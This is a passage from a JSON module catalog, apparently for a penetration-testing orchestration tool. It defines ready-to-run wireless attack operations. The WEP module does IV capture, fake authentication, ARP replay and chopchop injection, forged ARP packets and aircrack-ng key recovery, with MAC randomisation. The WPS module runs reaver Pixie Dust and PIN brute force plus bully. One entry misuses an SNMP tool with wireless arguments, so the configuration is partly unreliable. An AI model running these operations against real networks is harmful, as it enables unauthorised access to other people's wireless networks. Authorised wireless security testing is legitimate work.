              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "sort",
          "args": [
            "-u",
            "{artifacts}/ssid_wordlist.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        }
      ]
    },
    {
      "id": "wireless.wep-crack",
      "phase": "wireless",
      "label": "WEP CRACK",
      "summary": "Legacy WEP key recovery via ARP replay and statistical attack",
      "risk": "R2",
      "noise": "medium",
      "mitre": [
        "T1552.004"
      ],
      "platforms": [
        "linux"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 900,
      "opsec_safe": false,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "asset:ap"
      ],
      "inputs": [
        {
          "key": "iface",
          "type": "text",
          "required": false,
          "default": "wlan0mon"
        },
        {
          "key": "bssid",
          "type": "target",
          "required": true
        },
        {
          "key": "channel",
          "type": "port",
          "required": true
        },
        {
          "key": "ourmac",
          "type": "mac",
          "required": false
        },
        {
          "key": "ssid",
          "type": "text",
          "required": false
        }
      ],
      "operations": [
        {
          "name": "Wep Ivs Capture",
          "label": "Wep Ivs Capture",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wep_crack_wep_ivs_capture_airodump_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "ourmac",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ourmac"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "airodump-ng",
          "args": [
            "{iface}",
            "-c",
            "{channel}",
            "--bssid",
            "{bssid}",
            "-w",
            "{artifacts}/wep/ivs_cap",
            "--write-interval",
            "2"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Fake Auth Associate",
          "label": "Fake Auth Associate",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wep_crack_fake_auth_associate_aireplay_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "ourmac",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ourmac"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "aireplay-ng",
          "args": [
            "--fakeauth",
            "0",
            "-e",
            "{ssid}",
            "-a",
            "{bssid}",
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Arp Replay Inject",
          "label": "Arp Replay Inject",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wep_crack_arp_replay_inject_aireplay_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "ourmac",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ourmac"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "aireplay-ng",
          "args": [
            "--arpreplay",
            "-b",
            "{bssid}",
            "-x",
            "600",
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Chopchop Fragment Probe",
          "label": "Chopchop Fragment Probe",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wep_crack_chopchop_fragment_probe_aireplay_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "ourmac",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ourmac"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "aireplay-ng",
          "args": [
            "--chopchop",
            "-b",
            "{bssid}",
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Forged Arp Build",
          "label": "Forged Arp Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wep_crack_forged_arp_build_packetforge_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "ourmac",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ourmac"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "packetforge-ng",
          "args": [
            "-0",
            "-a",
            "{bssid}",
            "-h",
            "{ourmac}",
            "-j",
            "63",
            "-g",
            "63",
            "-l",
            "255",
            "-w",
            "{artifacts}/wep/arp.pcap"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Forged Arp Inject",
          "label": "Forged Arp Inject",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wep_crack_forged_arp_inject_aireplay_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "ourmac",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ourmac"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "aireplay-ng",
          "args": [
            "-2",
            "-r",
            "{artifacts}/wep/arp.pcap",
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Ptw Statistic Crack",
          "label": "Ptw Statistic Crack",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wep_crack_ptw_statistic_crack_aircrack_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "ourmac",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ourmac"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "aircrack-ng",
          "args": [
            "-K",
            "{artifacts}/wep/ivs_cap-01.cap"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Fms Korek Crack",
          "label": "Fms Korek Crack",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wep_crack_fms_korek_crack_aircrack_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "ourmac",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ourmac"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "aircrack-ng",
          "args": [
            "-b",
            "{bssid}",
            "{artifacts}/wep/ivs_cap-01.cap"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Iv Count Progress",
          "label": "Iv Count Progress",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wep_crack_iv_count_progress_wc.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "ourmac",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ourmac"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "wc",
          "args": [
            "-l",
            "{artifacts}/wep/ivs_cap-01.csv"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Data Frame Count Extract",
          "label": "Data Frame Count Extract",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wep_crack_data_frame_count_extract_grep.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "ourmac",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ourmac"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-oE",
            "#[0-9]+",
            "{artifacts}/wep/ivs_cap-01.csv"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Ivs Cap Verify",
          "label": "Ivs Cap Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wep_crack_ivs_cap_verify_file.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "ourmac",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ourmac"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{artifacts}/wep/ivs_cap-01.cap"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Wep Evidence Hash",
          "label": "Wep Evidence Hash",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wep_crack_wep_evidence_hash_sha256sum.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "ourmac",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ourmac"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{artifacts}/wep/ivs_cap-01.cap"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Iv Rate Monitor",
          "label": "Iv Rate Monitor",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wep_crack_iv_rate_monitor_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "ourmac",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ourmac"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "iv_monitor.py",
            "--in",
            "{artifacts}/wep/ivs_cap-01.csv"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Inject Mac Rotate",
          "label": "Inject Mac Rotate",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wep_crack_inject_mac_rotate_macchanger.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "ourmac",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ourmac"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "macchanger",
          "args": [
            "-r",
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Wep Report Build",
          "label": "Wep Report Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wep_crack_wep_report_build_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "ourmac",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ourmac"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "wep_report.py",
            "--in",
            "{artifacts}/wep/",
            "--out",
            "{artifacts}/wep_report.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Recovered Key Review",
          "label": "Recovered Key Review",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wep_crack_recovered_key_review_cat.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "ourmac",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ourmac"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "cat",
          "args": [
            "{artifacts}/wep/key.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Inject Capability Check",
          "label": "Inject Capability Check",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wep_crack_inject_capability_check_iw.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "ourmac",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ourmac"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "iw",
          "args": [
            "phy",
            "info"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        }
      ]
    },
    {
      "id": "wireless.wps-attacks",
      "phase": "wireless",
      "label": "WPS ATTACKS",
      "summary": "WPS Pixie Dust and PIN brute force testing",
      "risk": "R3",
      "noise": "high",
      "mitre": [
        "T1552.004"
      ],
      "platforms": [
        "linux"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 900,
      "opsec_safe": false,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "asset:ap"
      ],
      "inputs": [
        {
          "key": "iface",
          "type": "text",
          "required": false,
          "default": "wlan0mon"
        },
        {
          "key": "bssid",
          "type": "target",
          "required": true
        },
        {
          "key": "channel",
          "type": "port",
          "required": true
        },
        {
          "key": "pin",
          "type": "text",
          "required": false
        }
      ],
      "operations": [
        {
          "name": "Wps Ap Enumerate",
          "label": "Wps Ap Enumerate",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wps_attacks_wps_ap_enumerate_wash.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "pin",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pin"
            }
          ],
          "runner": "script",
          "binary": "wash",
          "args": [
            "-i",
            "{iface}",
            "-c",
            "{channel}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Pixie Dust Attack",
          "label": "Pixie Dust Attack",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wps_attacks_pixie_dust_attack_reaver.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "pin",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pin"
            }
          ],
          "runner": "script",
          "binary": "reaver",
          "args": [
            "-i",
            "{iface}",
            "-b",
            "{bssid}",
            "-K",
            "1",
            "-vv"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Full Pin Brute",
          "label": "Full Pin Brute",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wps_attacks_full_pin_brute_reaver.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "pin",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pin"
            }
          ],
          "runner": "script",
          "binary": "reaver",
          "args": [
            "-i",
            "{iface}",
            "-b",
            "{bssid}",
            "-vv",
            "--delay",
            "1"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Known Pin List Attack",
          "label": "Known Pin List Attack",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wps_attacks_known_pin_list_attack_reaver.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "pin",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pin"
            }
          ],
          "runner": "script",
          "binary": "reaver",
          "args": [
            "-i",
            "{iface}",
            "-b",
            "{bssid}",
            "-K",
            "2",
            "-n"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Bully Pin Brute",
          "label": "Bully Pin Brute",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wps_attacks_bully_pin_brute_bully.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "pin",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pin"
            }
          ],
          "runner": "script",
          "binary": "bully",
          "args": [
            "{iface}",
            "-b",
            "{bssid}",
            "-c",
            "{channel}",
            "-v",
            "4"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Pin List Verify Alternate",
          "label": "Pin List Verify Alternate",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wps_attacks_pin_list_verify_alternate_onesixtyone.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "pin",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pin"
            }
          ],
          "runner": "script",
          "binary": "onesixtyone",
          "args": [
            "{iface}",
            "{bssid}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Wps Pin Extract",
          "label": "Wps Pin Extract",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wps_attacks_wps_pin_extract_grep.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "pin",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pin"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-oE",
            "WPS PIN:\\\\s+[0-9]+",
            "{artifacts}/wps/reaver.log"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Locked Ap Marker Hunt",
          "label": "Locked Ap Marker Hunt",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wps_attacks_locked_ap_marker_hunt_grep.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "pin",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pin"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-iE",
            "locked|rate limit",
            "{artifacts}/wps/reaver.log"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Pin Checksum Validate",
          "label": "Pin Checksum Validate",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wps_attacks_pin_checksum_validate_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "pin",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pin"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "pin_check.py",
            "--pin",
            "{pin}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Wps Session Monitor",
          "label": "Wps Session Monitor",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wps_attacks_wps_session_monitor_airodump_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "pin",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pin"
            }
          ],
          "runner": "script",
          "binary": "airodump-ng",
          "args": [
            "{iface}",
            "-c",
            "{channel}",
            "--bssid",
            "{bssid}",
            "-w",
            "{artifacts}/wps/monitor"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Eap Wps Message Filter",
          "label": "Eap Wps Message Filter",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wps_attacks_eap_wps_message_filter_tshark.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "pin",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pin"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-r",
            "{artifacts}/wps/monitor-01.cap",
            "-Y",
            "eap",
            "-T",
            "fields",
            "-e",
            "eap.type",
            "-e",
            "eap.code"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Wps Log Verify",
          "label": "Wps Log Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wps_attacks_wps_log_verify_file.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
